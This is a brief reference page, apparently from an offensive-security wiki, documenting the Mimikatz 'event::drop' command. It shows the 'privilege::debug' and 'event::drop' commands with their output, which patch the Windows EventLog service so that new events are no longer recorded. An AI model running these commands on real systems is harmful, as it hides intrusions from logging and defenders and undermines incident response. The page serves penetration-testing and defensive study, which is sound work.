---
authors: ShutdownRepo
category: mimikatz
---

# drop

`event::drop` can be used to patch event services to avoid new events ( :warning: experimental)

```
mimikatz # privilege::debug
Privilege '20' OK
```

```
mimikatz # event::drop
"EventLog" service patched
```
